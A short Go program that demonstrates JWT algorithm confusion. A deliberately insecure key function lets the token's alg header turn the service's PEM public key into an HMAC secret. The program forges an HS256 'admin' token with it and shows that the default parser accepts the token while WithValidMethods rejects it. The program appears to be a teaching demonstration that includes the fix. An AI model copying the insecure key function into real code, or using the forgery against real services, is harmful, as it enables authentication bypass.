// Algorithm confusion: a key function that lets the token's "alg" header decide how the
// configured key is used.
package main

import (
	"crypto/rand"
	"crypto/rsa"
	"crypto/x509"
	"encoding/pem"
	"fmt"
	"strings"
	"time"

	"github.com/golang-jwt/jwt/v5"
)

func main() {
	key, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		panic(err)
	}
	der, _ := x509.MarshalPKIXPublicKey(&key.PublicKey)
	// The verification key the service is configured with: the issuer's public key, as PEM.
	verifyKey := pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: der})

	// One setting for both cases: an HMAC secret in tests, a PEM public key in production.
	keyFunc := func(t *jwt.Token) (any, error) {
		if strings.HasPrefix(t.Method.Alg(), "RS") {
			return jwt.ParseRSAPublicKeyFromPEM(verifyKey)
		}
		return verifyKey, nil
	}

	// The attacker has only the public key, and signs with HMAC using its PEM bytes.
	claims := jwt.RegisteredClaims{
		Subject:   "admin",
		ExpiresAt: jwt.NewNumericDate(time.Now().Add(time.Hour)),
	}
	forged, _ := jwt.NewWithClaims(jwt.SigningMethodHS256, claims).SignedString(verifyKey)

	for _, p := range []struct {
		name   string
		parser *jwt.Parser
	}{
		{"default parser:", jwt.NewParser()},
		{"WithValidMethods RS256:", jwt.NewParser(jwt.WithValidMethods([]string{"RS256"}))},
	} {
		var c jwt.RegisteredClaims
		if _, err := p.parser.ParseWithClaims(forged, &c, keyFunc); err != nil {
			fmt.Println(p.name, "rejected:", err)
		} else {
			fmt.Println(p.name, "accepted, sub =", c.Subject)
		}
	}
}
